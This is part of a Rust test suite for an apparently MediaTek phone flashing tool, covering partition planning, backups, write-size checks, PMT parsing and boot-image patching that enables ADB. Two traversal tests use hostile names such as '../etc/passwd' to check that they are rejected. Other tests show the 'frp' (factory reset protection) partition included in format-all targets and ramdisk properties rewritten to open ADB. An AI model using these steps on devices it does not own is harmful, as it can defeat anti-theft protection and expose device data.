                "{reserve} must never be a format-all target: {targets:?}"
            );
        }

        // oplus layout (ambio/aqibong/crew — A/B-slotted, 14 `_a` pairs each).
        let oplus_entries = vec![
            scatter_entry("frp", 0),
            scatter_entry("oplusreserve1", 0),
            scatter_entry("oplusreserve2", 0),
            scatter_entry("oplusreserve3", 0),
            scatter_entry("oplus_custom", 0),
            scatter_entry("boot", 0),
        ];
        let oplus_gpt = vec![
            "frp".to_string(),
            "oplusreserve1".to_string(),
            "oplusreserve2".to_string(),
            "oplusreserve3".to_string(),
            "oplus_custom".to_string(),
            "boot_a".to_string(),
            "boot_b".to_string(),
        ];
        let targets = format_all_targets(&oplus_entries, &oplus_gpt, false);
        assert!(targets.contains(&"frp".to_string()), "{targets:?}");
        // A/B resolution still applies to non-reserve partitions.
        assert!(targets.contains(&"boot_a".to_string()), "{targets:?}");
        for reserve in ["oplusreserve1", "oplusreserve2", "oplusreserve3", "oplus_custom"] {
            assert!(
                !targets.iter().any(|t| t == reserve),
                "{reserve} must never be a format-all target: {targets:?}"
            );
        }
    }

    #[test]
    fn backup_refuses_empty_partition_table() {
        let err = plan_backup(&[]).unwrap_err();
        assert!(matches!(err, BridgeError::InvalidArgument(_)), "{err:?}");
        assert!(err.to_string().contains("empty"), "{err}");

        // Only zero-size entries is also an empty backup.
        let zero = vec![("boot".to_string(), 0u64, 0u64)];
        assert!(plan_backup(&zero).is_err());

        let mixed = vec![
            ("boot".to_string(), 0x1000u64, 0x2000u64),
            ("empty".to_string(), 0x3000u64, 0u64),
        ];
        let plan = plan_backup(&mixed).unwrap();
        assert_eq!(plan.len(), 1);
        assert_eq!(plan[0].0, "boot");
    }

    #[test]
    fn da_spec_classification() {
        assert_eq!(classify_da_spec("auto").unwrap(), DaSource::Bundled);
        assert_eq!(classify_da_spec(" AUTO ").unwrap(), DaSource::Bundled);
        let err = classify_da_spec("/definitely/missing/da.bin").unwrap_err();
        assert!(matches!(err, BridgeError::InvalidArgument(_)), "{err:?}");
        assert!(err.to_string().contains("DA file not found"), "{err}");
        // An existing directory classifies as a container dir; the resolver
        // rejects it later if no V5/V6 container is present.
        let dir = tempfile::tempdir().unwrap();
        assert_eq!(
            classify_da_spec(&dir.path().to_string_lossy()).unwrap(),
            DaSource::ContainerDir(dir.path().to_path_buf())
        );
        let err = classify_da_spec("not-a-spec").unwrap_err();
        assert!(err.to_string().contains("da_spec"), "{err}");
    }

    #[test]
    fn write_fit_check_allows_image_inside_partition() {
        // Exact fit and a smaller image are both fine.
        assert!(check_write_fits("boot", 0x200000, 0x4000000, 0x200000, 0x4000000).is_ok());
        assert!(check_write_fits("boot", 0x200000, 0x1000, 0x200000, 0x4000000).is_ok());
        // No GPT size info: the check cannot judge, so it must not block.
        assert!(check_write_fits("boot", 0x200000, 0x4000000, 0x200000, 0).is_ok());
    }

    #[test]
    fn write_fit_check_rejects_overrun_and_early_start() {
        // One byte past the partition would clobber the neighbour.
        let err = check_write_fits("boot", 0x200000, 0x4000001, 0x200000, 0x4000000).unwrap_err();
        assert!(err.contains("does not fit"), "{err}");
        assert!(err.contains("by 1 bytes"), "{err}");
        // A write starting before the partition is equally unsafe.
        let err = check_write_fits("boot", 0x100000, 0x1000, 0x200000, 0x4000000).unwrap_err();
        assert!(err.contains("before the partition start"), "{err}");
        // Overflowing address arithmetic is caught, not wrapped.
        let err = check_write_fits("boot", u64::MAX - 8, 0x1000, 0, u64::MAX).unwrap_err();
        assert!(err.contains("overflows"), "{err}");
    }

    #[test]
    fn ack_timeout_scales_and_caps() {
        assert_eq!(ack_timeout(0), std::time::Duration::from_secs(10));
        assert_eq!(
            ack_timeout(1024 * 1024),
            std::time::Duration::from_secs(11)
        );
        assert_eq!(
            ack_timeout(1024 * 1024 * 1024),
            std::time::Duration::from_secs(60)
        );
    }

    #[test]
    fn transient_errors_are_retried_but_protocol_errors_are_not() {
        // Bus-level glitches: one retry is worth it.
        assert!(transient_usb_error("bulk read: timeout (got 0/1048576 bytes)"));
        assert!(transient_usb_error("bulk write: pipe error (wrote 4096/65536 bytes)"));
        assert!(transient_usb_error("short read: got 3 of 2 bytes"));
        assert!(transient_usb_error("bulk write stalled at 0/512 bytes"));
        // The DA disagreed about the protocol: retrying would only repeat it.
        assert!(!transient_usb_error("write ack mismatch: [F2, 01]"));
        assert!(!transient_usb_error("read file: No such file or directory"));
        assert!(!transient_usb_error("refusing to write 'boot': empty image"));
    }

    #[test]
    fn gpt_overlaps_flags_only_real_collisions() {
        let parts = vec![
            ("preloader".to_string(), 0u64, 0x200000u64),
            ("boot".to_string(), 0x200000, 0x4000000),
            ("vbmeta".to_string(), 0x4200000, 0x1000),
        ];
        assert!(gpt_overlaps(&parts).is_empty());

        // boot now runs one sector into vbmeta.
        let parts = vec![
            ("boot".to_string(), 0x200000u64, 0x4000000u64),
            ("vbmeta".to_string(), 0x41FF000, 0x1000),
        ];
        assert_eq!(
            gpt_overlaps(&parts),
            vec![("boot".to_string(), "vbmeta".to_string())]
        );

        // Zero-size entries carry no extent and must not collide.
        let parts = vec![
            ("a".to_string(), 0u64, 0x1000u64),
            ("zero".to_string(), 0x800, 0u64),
            ("b".to_string(), 0x1000, 0x1000),
        ];
        assert!(gpt_overlaps(&parts).is_empty());
    }

    #[test]
    fn fresh_image_path_never_targets_an_existing_backup() {
        let dir = tempfile::tempdir().unwrap();
        let base = dir.path().join("boot.preflash.img");
        // Nothing there yet: the natural name is used.
        assert_eq!(
            fresh_image_path(dir.path(), "boot.preflash.img").unwrap(),
            base
        );
        std::fs::write(&base, b"original").unwrap();
        // Taken: a second undo image must not overwrite the pristine one.
        let second = fresh_image_path(dir.path(), "boot.preflash.img").unwrap();
        assert_ne!(second, base);
        assert_eq!(second, dir.path().join("boot.preflash-2.img"));
        std::fs::write(&second, b"second").unwrap();
        assert_eq!(
            fresh_image_path(dir.path(), "boot.preflash.img").unwrap(),
            dir.path().join("boot.preflash-3.img")
        );
        // A hostile name still cannot escape the directory.
        assert!(fresh_image_path(dir.path(), "../boot.img").is_err());
    }

    #[test]
    fn save_unique_image_preserves_the_first_undo_image() {
        let dir = tempfile::tempdir().unwrap();
        let first = save_unique_image(dir.path(), "boot.preflash.img", b"stock").unwrap();
        assert_eq!(std::fs::read(&first).unwrap(), b"stock");

        // Same bytes again: the existing image is reused, no copy is piled up.
        let again = save_unique_image(dir.path(), "boot.preflash.img", b"stock").unwrap();
        assert_eq!(again, first);
        assert_eq!(std::fs::read_dir(dir.path()).unwrap().count(), 1);

        // Different bytes: the pristine image survives and the new one lands
        // beside it, because the first copy may be the only way back.
        let second = save_unique_image(dir.path(), "boot.preflash.img", b"patched").unwrap();
        assert_ne!(second, first);
        assert_eq!(std::fs::read(&first).unwrap(), b"stock");
        assert_eq!(std::fs::read(&second).unwrap(), b"patched");
    }

    #[test]
    fn preflash_backup_path_rejects_traversal() {
        let dir = std::path::Path::new("/tmp/bk");
        assert_eq!(
            preflash_backup_path(dir, "boot_a").unwrap(),
            std::path::PathBuf::from("/tmp/bk/boot_a.preflash.img")
        );
        // A hostile GPT name must not escape the backup directory.
        assert!(preflash_backup_path(dir, "../etc/passwd").is_err());
        assert!(preflash_backup_path(dir, "a/b").is_err());
        assert!(preflash_backup_path(dir, "").is_err());
    }

    #[test]
    fn raw_region_plans_pieces_across_partitions() {
        let parts = vec![
            ("boot_a".to_string(), 0x1000u64, 0x1000u64),
            ("vbmeta_a".to_string(), 0x2000, 0x1000),
            ("super".to_string(), 0x10000, 0x100000),
        ];
        // Fully inside one partition.
        assert_eq!(
            plan_raw_region(&parts, 0x1400, 0x100).unwrap(),
            vec![("boot_a".to_string(), 0x1400, 0x100)]
        );
        // Exactly one whole partition.
        assert_eq!(
            plan_raw_region(&parts, 0x1000, 0x1000).unwrap(),
            vec![("boot_a".to_string(), 0x1000, 0x1000)]
        );
        // Spans two adjacent partitions.
        assert_eq!(
            plan_raw_region(&parts, 0x1800, 0x1000).unwrap(),
            vec![
                ("boot_a".to_string(), 0x1800, 0x800),
                ("vbmeta_a".to_string(), 0x2000, 0x800),
            ]
        );
    }

    #[test]
    fn raw_region_refuses_gaps_outside_and_overflow() {
        let parts = vec![
            ("a".to_string(), 0x1000u64, 0x1000u64),
            ("b".to_string(), 0x3000, 0x1000),
        ];
        // Gap between a and b: nothing is written.
        assert!(plan_raw_region(&parts, 0x1F00, 0x1200).is_err());
        // Entirely outside the table.
        assert!(plan_raw_region(&parts, 0, 0x100).is_err());
        // Past the last partition.
        assert!(plan_raw_region(&parts, 0x3F00, 0x200).is_err());
        // Zero length and address overflow are rejected up front.
        assert!(plan_raw_region(&parts, 0x1000, 0).is_err());
        assert!(plan_raw_region(&parts, u64::MAX - 4, 0x100).is_err());
    }

    #[test]
    fn offset_args_accept_hex_decimal_and_sizes() {
        assert_eq!(parse_offset_arg("0x200000").unwrap(), 0x200000);
        assert_eq!(parse_offset_arg("0X10").unwrap(), 0x10);
        assert_eq!(parse_offset_arg("2097152").unwrap(), 2 * 1024 * 1024);
        assert_eq!(parse_offset_arg("64MB").unwrap(), 64 * 1024 * 1024);
        assert!(parse_offset_arg("0xzz").is_err());
        assert!(parse_offset_arg("").is_err());
    }

    #[test]
    fn checkpoint_round_trips_and_detects_completed_entries() {
        let dir = std::env::temp_dir();
        let path = dir.join("fp_checkpoint_test.json");
        let _ = std::fs::remove_file(&path);
        let path_str = path.to_string_lossy().to_string();

        let mut cp = FlashCheckpoint::default();
        assert!(!checkpoint_already_done(&cp, "boot", "abc"));
        cp.entries.push(FlashCheckpointEntry {
            partition: "boot".to_string(),
            image_sha256: "abc".to_string(),
            ok: true,
        });
        save_checkpoint(&path_str, &cp).unwrap();
        let loaded = load_checkpoint(&path_str).unwrap();
        assert!(checkpoint_already_done(&loaded, "boot", "abc"));
        // A different image hash does not count as done.
        assert!(!checkpoint_already_done(&loaded, "boot", "def"));
        // A failed entry does not count.
        let mut cp2 = FlashCheckpoint::default();
        cp2.entries.push(FlashCheckpointEntry {
            partition: "boot".to_string(),
            image_sha256: "abc".to_string(),
            ok: false,
        });
        assert!(!checkpoint_already_done(&cp2, "boot", "abc"));

        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn checkpoint_load_returns_none_for_missing_or_corrupt() {
        let dir = std::env::temp_dir();
        let path = dir.join("fp_checkpoint_missing.json");
        let _ = std::fs::remove_file(&path);
        assert!(load_checkpoint(&path.to_string_lossy()).is_none());
        std::fs::write(&path, "{ not json").unwrap();
        assert!(load_checkpoint(&path.to_string_lossy()).is_none());
        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn pmt_v1_parses_entries() {
        // Synthetic PMTv1: magic "1vTP", 2 entries at 0x8 stride 0x58.
        let mut buf = vec![0u8; 0x8 + 2 * 0x58];
        buf[0..4].copy_from_slice(b"1vTP");
        // entry 0: "boot" @ offset 0x1088 (-> lba 0x1000) size 0x2000
        let e0 = 0x8;
        buf[e0..e0 + 4].copy_from_slice(b"boot");
        buf[e0 + 64..e0 + 72].copy_from_slice(&0x2000u64.to_le_bytes());
        buf[e0 + 80..e0 + 88].copy_from_slice(&0x1088u64.to_le_bytes());
        // entry 1: "userdata" @ offset 0x100088 (-> lba 0x100000) size 0x1000000
        let e1 = 0x8 + 0x58;
        buf[e1..e1 + 8].copy_from_slice(b"userdata");
        buf[e1 + 64..e1 + 72].copy_from_slice(&0x1000000u64.to_le_bytes());
        buf[e1 + 80..e1 + 88].copy_from_slice(&0x100088u64.to_le_bytes());

        let parts = parse_pmt_table(&buf).unwrap();
        assert_eq!(parts.len(), 2);
        assert_eq!(parts[0], ("boot".to_string(), 0x1000, 0x2000));
        assert_eq!(parts[1], ("userdata".to_string(), 0x100000, 0x1000000));
    }

    #[test]
    fn pmt_v3_parses_entries() {
        let mut buf = vec![0u8; 0x8 + 2 * 0x58];
        buf[0..4].copy_from_slice(b"3vTP");
        let e0 = 0x8;
        buf[e0..e0 + 4].copy_from_slice(b"boot");
        buf[e0 + 64..e0 + 72].copy_from_slice(&0x2000u64.to_le_bytes());
        buf[e0 + 72..e0 + 80].copy_from_slice(&0x1000u64.to_le_bytes());
        let e1 = 0x8 + 0x58;
        buf[e1..e1 + 8].copy_from_slice(b"userdata");
        buf[e1 + 64..e1 + 72].copy_from_slice(&0x1000000u64.to_le_bytes());
        buf[e1 + 72..e1 + 80].copy_from_slice(&0x100000u64.to_le_bytes());

        let parts = parse_pmt_table(&buf).unwrap();
        assert_eq!(parts.len(), 2);
        assert_eq!(parts[0], ("boot".to_string(), 0x1000, 0x2000));
        assert_eq!(parts[1], ("userdata".to_string(), 0x100000, 0x1000000));
    }

    #[test]
    fn pmt_rejects_garbage() {
        assert!(parse_pmt_table(&[0u8; 256]).is_err());
        assert!(parse_pmt_table(b"GPT    ").is_err());
    }
    // ------------------------------------------------------------------
    // ADB enable target resolution (no USB, no patching).
    // ------------------------------------------------------------------

    fn scatter_with(entries: Vec<ScatterEntry>) -> ScatterFile {
        ScatterFile {
            entries,
            version: "1.0".to_string(),
            platform: "MT6765".to_string(),
            project: "test".to_string(),
            block_size: 512,
        }
    }

    #[test]
    fn adb_boot_target_prefers_scatter_then_gpt() {
        let gpt = vec![
            ("boot".to_string(), 0x9000, 0x800),
            ("boot_a".to_string(), 0x2000, 0x1000),
            ("boot_b".to_string(), 0x3000, 0x1000),
        ];
        // The scatter wins over the GPT and "boot" wins over boot_a/boot_b.
        let scatter = scatter_with(vec![scatter_entry("boot_b", 0), scatter_entry("boot", 0)]);
        assert_eq!(
            resolve_boot_target(Some(&scatter), &gpt).unwrap(),
            ("boot".to_string(), 0, 0x1000)
        );

        // Scatter without a boot entry: GPT fallback keeps boot > boot_a > boot_b.
        let scatter = scatter_with(vec![scatter_entry("system", 0)]);
        assert_eq!(
            resolve_boot_target(Some(&scatter), &gpt).unwrap(),
            ("boot".to_string(), 0x9000, 0x800)
        );
        let gpt_no_boot = vec![
            ("boot_b".to_string(), 0x3000, 0x1000),
            ("boot_a".to_string(), 0x2000, 0x1000),
        ];
        assert_eq!(
            resolve_boot_target(Some(&scatter), &gpt_no_boot).unwrap(),
            ("boot_a".to_string(), 0x2000, 0x1000)
        );
        assert_eq!(
            resolve_boot_target(None, &gpt_no_boot).unwrap(),
            ("boot_a".to_string(), 0x2000, 0x1000)
        );
        assert!(resolve_boot_target(None, &[]).is_none());
    }

    #[test]
    fn adb_named_target_uses_the_same_preference_order() {
        let gpt = vec![("vbmeta".to_string(), 0x5000, 0x100)];
        let scatter = scatter_with(vec![scatter_entry("vbmeta_b", 0)]);
        assert_eq!(
            resolve_named_target(&["vbmeta", "vbmeta_a", "vbmeta_b"], Some(&scatter), &gpt)
                .unwrap(),
            ("vbmeta_b".to_string(), 0, 0x1000)
        );
        let scatter = scatter_with(vec![scatter_entry("system", 0)]);
        assert_eq!(
            resolve_named_target(&["vbmeta", "vbmeta_a", "vbmeta_b"], Some(&scatter), &gpt)
                .unwrap(),
            ("vbmeta".to_string(), 0x5000, 0x100)
        );
        assert!(resolve_named_target(&["vbmeta"], None, &[]).is_none());
    }

    #[test]
    fn adb_patched_image_must_fit_the_partition() {
        assert!(ensure_image_fits("boot", 0x1000, 0x1000).is_ok());
        let err = ensure_image_fits("boot", 0x1001, 0x1000).unwrap_err();
        assert!(err.contains("boot"), "{err}");
        assert!(err.contains("4097") && err.contains("4096"), "{err}");
    }

    #[test]
    fn adb_enable_options_default_to_a_real_verified_run() {
        let opts = AdbEnableOptions::default();
        assert!(!opts.dry_run);
        assert!(!opts.no_verify, "verify-after-write must stay on by default");
        assert!(!opts.patch_vbmeta);
        assert!(opts.reboot);
        assert!(!opts.out_dir.is_empty());
    }

    // ------------------------------------------------------------------
    // Boot image extent: patch the image, never the partition padding.
    // ------------------------------------------------------------------

    fn align_up(n: usize, page: usize) -> usize {
        n.div_ceil(page) * page
    }

    /// Synthetic boot image whose declared sections have `page` granularity.
    fn synthetic_boot(
        page: u32,
        kernel: u32,
        ramdisk: u32,
        second: u32,
        header_version: u32,
        recovery_dtbo: u32,
        dtb: u32,
    ) -> Vec<u8> {
        let p = page as usize;
        let mut img = vec![0u8; p.max(1664)];
        img[..8].copy_from_slice(b"ANDROID!");
        img[8..12].copy_from_slice(&kernel.to_le_bytes());
        img[16..20].copy_from_slice(&ramdisk.to_le_bytes());
        img[24..28].copy_from_slice(&second.to_le_bytes());
        img[36..40].copy_from_slice(&page.to_le_bytes());
        img[40..44].copy_from_slice(&header_version.to_le_bytes());
        img[1632..1636].copy_from_slice(&recovery_dtbo.to_le_bytes());
        img[1648..1652].copy_from_slice(&dtb.to_le_bytes());
        let mut size = p
            + align_up(kernel as usize, p)
            + align_up(ramdisk as usize, p)
            + align_up(second as usize, p);
        if header_version >= 1 {
            size += align_up(recovery_dtbo as usize, p);
        }
        if header_version >= 2 {
            size += align_up(dtb as usize, p);
        }
        img.resize(size, 0);
        img
    }

    fn cpio_newc(name: &str, data: &[u8]) -> Vec<u8> {
        let mut hdr = vec![b'0'; 110];
        hdr[0..6].copy_from_slice(b"070701");
        hdr[54..62].copy_from_slice(format!("{:08X}", data.len()).as_bytes());
        hdr[94..102].copy_from_slice(format!("{:08X}", name.len() + 1).as_bytes());
        let mut e = hdr;
        e.extend_from_slice(name.as_bytes());
        e.push(0);
        while e.len() % 4 != 0 {
            e.push(0);
        }
        e.extend_from_slice(data);
        while e.len() % 4 != 0 {
            e.push(0);
        }
        e
    }

    fn gzip_best(data: &[u8]) -> Vec<u8> {
        use flate2::Compression;
        let mut enc = flate2::GzBuilder::new()
            .mtime(0)
            .write(Vec::new(), Compression::best());
        enc.write_all(data).unwrap();
        enc.finish().unwrap()
    }

    /// Poorly compressible filler keeps the gzip size tracking the raw size,
    /// so appending the ADB props reliably grows the patched image.
    fn pseudo_random(len: usize) -> Vec<u8> {
        let mut out = Vec::with_capacity(len);
        let mut x = 0x1234_5678u32;
        for _ in 0..len {
            x = x.wrapping_mul(1_664_525).wrapping_add(1_013_904_223);
            out.push((x >> 24) as u8);
        }
        out
    }

    fn boot_image_with_prop() -> Vec<u8> {
        let page = 2048u32;
        let p = page as usize;
        let mut rd_raw = cpio_newc("default.prop", b"ro.adb.secure=1\nro.debuggable=0\n");
        rd_raw.extend_from_slice(&cpio_newc("filler", &pseudo_random(8192)));
        rd_raw.extend_from_slice(&cpio_newc("TRAILER!!!", b""));
        let rd = gzip_best(&rd_raw);
        let kernel = vec![0u8; 100];

        let mut img = vec![0u8; p];
        img[..8].copy_from_slice(b"ANDROID!");
        img[8..12].copy_from_slice(&(kernel.len() as u32).to_le_bytes());
        img[16..20].copy_from_slice(&(rd.len() as u32).to_le_bytes());
        img[36..40].copy_from_slice(&page.to_le_bytes());
        img.extend_from_slice(&kernel);
        img.resize(p + align_up(kernel.len(), p), 0);
        img.extend_from_slice(&rd);
        img.resize(align_up(img.len(), p), 0);
        img
    }

    #[test]
    fn boot_image_extent_ignores_partition_padding() {
        let img = synthetic_boot(2048, 100, 3000, 0, 0, 0, 0);
        let extent = boot_image_extent(&img).unwrap();
        assert_eq!(extent, 2048 + 2048 + 4096);

        // The same image inside a padded partition dump has the same extent.
        let mut partition = img;
        partition.resize(1 << 20, 0);
        assert_eq!(boot_image_extent(&partition).unwrap(), extent);
    }

    #[test]
    fn boot_image_extent_adds_v1_and_v2_tails() {
        // v1 appends one aligned page for the recovery DTBO.
        let v1 = synthetic_boot(2048, 100, 100, 0, 1, 100, 0);
        assert_eq!(boot_image_extent(&v1).unwrap(), 4 * 2048);
        // v2 appends one aligned page for recovery DTBO and one for the DTB.
        let v2 = synthetic_boot(2048, 100, 100, 0, 2, 100, 100);
        assert_eq!(boot_image_extent(&v2).unwrap(), 5 * 2048);
        // Larger sections are rounded up, never truncated.
        let v2 = synthetic_boot(2048, 5000, 100, 0, 2, 5000, 9000);
        assert_eq!(boot_image_extent(&v2).unwrap(), 13 * 2048);
    }

    #[test]
    fn boot_image_extent_rejects_gki_v3() {
        let img = synthetic_boot(2048, 100, 100, 0, 3, 0, 0);
        let err = boot_image_extent(&img).unwrap_err();
        assert!(err.contains("v3") && err.contains("GKI"), "{err}");
    }

    #[test]
    fn adb_enable_patches_only_the_image_extent_not_partition_padding() {
        // A synthetic partition: the boot image plus the vendor's zero padding.
        let mut partition = boot_image_with_prop();
        let extent = boot_image_extent(&partition).unwrap();
        assert!(extent < 1 << 20, "synthetic image unexpectedly large");
        partition.resize(1 << 20, 0);

        let dir = tempfile::tempdir().unwrap();
        let image = dir.path().join("boot.image.img");
        let patched_path = dir.path().join("boot.adb.img");
        fs::write(&image, &partition[..extent]).unwrap();
        crate::imgtools::boot_patch_adb_cli(
            image.to_str().unwrap(),
            patched_path.to_str().unwrap(),
            None,
        )
        .unwrap();
        let patched = fs::read(&patched_path).unwrap();

        assert!(
            patched.len() > extent,
            "the ADB props must grow the ramdisk ({} bytes for a {extent}-byte image)",
            patched.len()
        );
        // The fixed path fits; the old whole-partition path did not, because
        // the patcher appends the padding it is handed plus the growth.
        assert!(ensure_image_fits("boot", patched.len() as u64, partition.len() as u64).is_ok());
        let whole_partition_path = patched.len() as u64 + (partition.len() - extent) as u64;
        assert!(
            ensure_image_fits("boot", whole_partition_path, partition.len() as u64).is_err(),
            "regression: a whole-partition dump must not fit once the ramdisk grows"
        );
    }
}
